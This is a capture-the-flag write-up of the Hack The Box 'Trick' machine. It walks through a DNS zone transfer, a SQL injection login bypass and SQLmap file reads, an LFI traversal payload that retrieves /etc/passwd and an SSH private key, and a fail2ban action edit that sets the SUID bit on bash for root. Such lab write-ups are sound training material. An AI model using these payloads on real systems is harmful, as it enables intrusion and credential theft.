---
title: "HTB Trick - Writeup"
date: 2026-09-03
summary: "DNS zone transfer to SQL injection, LFI, SSH access, and a fail2ban privilege escalation."
category: "Hack The Box"
os: "Linux"
difficulty: "Easy"
tags: ["htb", "linux", "dns", "sql-injection", "lfi", "fail2ban"]
status: "retired"
draft: false
---

Trick is an Easy Linux box from Hack The Box, and it was a good reminder not to ignore DNS during enumeration. What looked like a basic web server turned into a chain of hidden virtual hosts, SQL injection, local file inclusion, and finally a fail2ban misconfiguration that gave me root.

I used the following IP throughout the writeup. If you're following along on your own instance, replace it with yours.

```text
10.129.57.86
```

## Attack Path

1. Enumerate SSH, SMTP, DNS, and HTTP.
2. Query the target's DNS server and transfer the `trick.htb` zone to discover the payroll site.
3. Use SQL injection in the payroll login, then SQLmap's file-read capability to find another virtual host in Nginx's configuration.
4. Exploit LFI on the marketing site to retrieve Michael's SSH key and log in as him.
5. Replace a fail2ban action file using directory permissions, restart fail2ban through `sudo`, and trigger the modified ban action to get root.

## Enumeration

I started with a full TCP scan, then checked the interesting ports with default scripts and version detection.

```bash
nmap 10.129.57.86 -Pn -sV -p- -T5
nmap 10.129.57.86 -Pn -sVC -p22,25,53,80 -T5
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2
25/tcp open  smtp?
53/tcp open  domain  ISC BIND 9.11.5-P4-5.1+deb10u7
80/tcp open  http    nginx 1.14.2
|_http-title: Coming Soon - Start Bootstrap Theme
```


HTTP showed a *Coming Soon* page. Directory fuzzing didn't give me much, and a Gobuster virtual-host scan with `subdomains-top1million-20000.txt` also came back empty.

Port 53 was more interesting. My first reverse lookup went to the configured public DNS resolver and failed:

```bash
dig -x 10.129.57.86
```

```text
status: NXDOMAIN
SERVER: 1.1.1.1#53
```

Then I pointed `dig` at the BIND server on the box itself:

```bash
dig -x 10.129.57.86 @10.129.57.86
```

```text
;; ANSWER SECTION:
86.57.129.10.in-addr.arpa. 604800 IN PTR trick.htb.
```

Now I had a hostname: `trick.htb`. After adding it to `/etc/hosts`, I tried an AXFR zone transfer against the same DNS server.

```bash
dig axfr trick.htb @10.129.57.86
```

```text
trick.htb.                  IN SOA   trick.htb. root.trick.htb. ...
trick.htb.                  IN NS    trick.htb.
trick.htb.                  IN A     127.0.0.1
trick.htb.                  IN AAAA  ::1
preprod-payroll.trick.htb.  IN CNAME trick.htb.
```

That gave me `preprod-payroll.trick.htb`, which I also added to `/etc/hosts`. Unlike the main site, this one had a login page.

## Payroll: SQL Injection

<figure>
  <img src="../../images/trick/payroll-login.png" alt="Payroll login form on preprod-payroll.trick.htb" width="2559" height="1122" loading="lazy" decoding="async" />
  <figcaption><em>Payroll login page discovered through the DNS zone transfer.</em></figcaption>
</figure>

I looked for hardcoded credentials first but didn't find anything. A simple SQL injection in the username field did work:

```text
admin' OR 1=1-- -
```

<figure>
  <img src="../../images/trick/payroll-dashboard.png" alt="Payroll application showing Welcome back Administrator after the SQL injection login bypass" width="2559" height="1115" loading="lazy" decoding="async" />
  <figcaption><em>Logged in as Administrator after the SQLi payload.</em></figcaption>
</figure>

I got past the login, so I captured the POST request in Burp Suite and saved it as `req.txt`. The important part is the `*` on the username parameter, which tells SQLmap where to test.

```http
POST /ajax.php?action=login HTTP/1.1
Host: preprod-payroll.trick.htb
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Cookie: PHPSESSID=<redacted>

username=1*&password=xxxxxx
```

```bash
sqlmap -r req.txt --current-user --dbms=mysql --privileges
```

```text
Parameter: #1* ((custom) POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)

current user: 'remo@localhost'

database management system users privileges:
[*] %remo% [1]:
    privilege: FILE
```

The database user was `remo@localhost`, and it had MySQL's `FILE` privilege. That made file reads worth trying. The privilege doesn't automatically mean every file on the system is readable; filesystem permissions and MySQL's file-access restrictions still apply. 

In this case, though, SQLmap was able to read the Nginx configuration.

### Finding another virtual host

The first read of `/etc/nginx/nginx.conf` mostly pointed me toward the `sites-enabled` directory. Time-based blind extraction was slow, so I allowed SQLmap to try other injection techniques as well.

```bash
sqlmap -r req.txt --dbms=mysql --file-read=/etc/nginx/nginx.conf --level 5 --risk 3 --technique=BEUS --batch

sqlmap -r req.txt --dbms=mysql --file-read=/etc/nginx/sites-enabled/default --level 5 --risk 3 --technique=BEUS --batch
```

The second file was the useful one. Here's the relevant part, trimmed down to the virtual-host settings:

```nginx
server {
    listen 80 default_server;
    server_name trick.htb;
    root /var/www/html;
}

server {
    listen 80;
    server_name preprod-marketing.trick.htb;
    root /var/www/market;
    index index.php;
    location ~ \.php$ {
        fastcgi_pass unix:/run/php/php7.3-fpm-michael.sock;
    }
}

server {
    listen 80;
    server_name preprod-payroll.trick.htb;
    root /var/www/payroll;
    index index.php;
}
```

So the DNS zone transfer had exposed the payroll site, and the SQL injection on that site exposed the marketing site: `preprod-marketing.trick.htb`. The PHP-FPM socket name also contained `michael`, which was worth remembering.

I added the new hostname to `/etc/hosts` and moved on.

## Marketing: Local File Inclusion

The marketing page had navigation tabs, and clicking them changed a `page` parameter in the URL. That's the sort of parameter I always want to test for LFI.

<figure>
  <img src="../../images/trick/marketing-home.png" alt="Marketing site home page at preprod-marketing.trick.htb with navigation tabs" width="2558" height="1112" loading="lazy" decoding="async" />
  <figcaption><em>The marketing vhost, with a page parameter controlled by its navigation.</em></figcaption>
</figure>

I tried a straightforward traversal first:

```text
http://preprod-marketing.trick.htb/index.php?page=../../../../../../../../etc/passwd
```

Blank page. That could have meant a few things, but `/etc/passwd` should exist, so I tried a common bypass for applications that strip `../` only once:

```text
http://preprod-marketing.trick.htb/index.php?page=....//....//....//....//....//....//....//etc/passwd
```

This time it worked. With a naive replacement filter, removing the `../` inside `....//` can leave another `../` behind.

<figure>
  <img src="../../images/trick/marketing-passwd-lfi.png" alt="Browser showing the contents of /etc/passwd returned through the marketing page LFI" width="2559" height="275" loading="lazy" decoding="async" />
  <figcaption><em>The successful LFI response displaying /etc/passwd, including the michael account.</em></figcaption>
</figure>

I found `michael` in `/etc/passwd` and tried reading his SSH private key:

```text
http://preprod-marketing.trick.htb/index.php?page=....//....//....//....//....//....//....//home/michael/.ssh/id_rsa
```

The application returned an OpenSSH private key. The response formatting was messy, so I cleaned it up and saved it locally as `michael_id_rsa`.

```text
-----BEGIN OPENSSH PRIVATE KEY-----
<key redacted>
-----END OPENSSH PRIVATE KEY-----
```

I won't include the actual key here; the important part is that the LFI exposed it. Once the file had the right format and permissions, I could log in over SSH:

```bash
chmod 600 michael_id_rsa
ssh -i michael_id_rsa michael@10.129.57.86
```

That gave me a shell as `michael` and the user flag.

## Privilege Escalation: fail2ban

After getting in, I checked Michael's home directory and his sudo permissions. This stood out:

```bash
sudo -l
```

```text
User michael may run the following commands on trick:
    (root) NOPASSWD: /etc/init.d/fail2ban restart
```

I could restart fail2ban as root without a password. Fail2ban watches for events such as repeated SSH login failures and executes configured actions when it bans an IP, usually by changing firewall rules.

The restart permission alone wasn't enough. I needed a way to influence an action that fail2ban would execute as root.

### The permissions that made it possible

```bash
id
ls -ld /etc/fail2ban/action.d
```

```text
uid=1001(michael) gid=1001(michael) groups=1001(michael),1002(security)
drwxrwx--- 2 root security 4096 Sep 4 18:45 /etc/fail2ban/action.d
```

Michael belonged to the `security` group, and that group had write and execute permissions on `/etc/fail2ban/action.d`.

The action file I was interested in was `iptables-multiport.conf`. Its `actionban` setting normally runs an `iptables` command when fail2ban decides to ban an IP:

```ini
actionban = <iptables> -I f2b-<name> 1 -s <ip> -j <blocktype>
```

My first approach was to copy the file to my own directory, modify its `actionban` command, and try to write it back. That failed with **permission denied**: being allowed to write to the directory didn't mean I could overwrite the root-owned file's contents directly.

The useful distinction was that I *could* rename and create files inside that directory. So, from `/etc/fail2ban/action.d`, I moved the original file aside and recreated it from the backup:

```bash
mv iptables-multiport.conf .old
cp .old iptables-multiport.conf
ls -l iptables-multiport.conf
```

```text
-rw-r--r-- 1 michael michael 1420 Sep 4 20:23 iptables-multiport.conf
```

Now the replacement file belonged to `michael`, so I could edit its `actionban` setting. I changed the action from a firewall command to one that would set the SUID bit on `/bin/bash` when fail2ban executed it as root.

For reference, the replacement command would be equivalent to:

```ini
actionban = chmod u+s /bin/bash
```

### Triggering the action

I restarted fail2ban using the sudo rule:

```bash
sudo /etc/init.d/fail2ban restart
```

The last step was to make fail2ban actually execute `actionban`. I sent repeated failed SSH login attempts from my attacking machine to trigger a ban. Hydra or Medusa can be used for this. Once the action fired, I checked `/bin/bash`:

```bash
ls -l /bin/bash
```

```text
-rwsr-xr-x 1 root root 1168776 Apr 18 2019 /bin/bash
```

That `s` in the owner's execute position shows the SUID bit was set. I then ran:

```bash
bash -p
```

The `-p` option keeps the effective privileges, giving me a root shell.

## What I Took Away

- **DNS was the first real lead.** Web fuzzing didn't find the payroll host, but a reverse lookup against the target and an AXFR transfer did.
- **One vulnerability led to the next.** The payroll SQL injection didn't need to give me a shell. Reading the Nginx vhost configuration was enough to find a different attack surface.
- **The failed LFI payload mattered.** Testing `....//` after the plain `../` payload returned a blank page made the difference.
- **Directory permissions are easy to underestimate.** I couldn't overwrite a root-owned fail2ban file, but I could rename it and create a new file with the same name.
- **A limited sudo rule can still be dangerous.** Here, the restart permission became useful because I could also control an action the service would run as root.

That was Trick: a few small misconfigurations chained together, with DNS doing most of the work at the start.
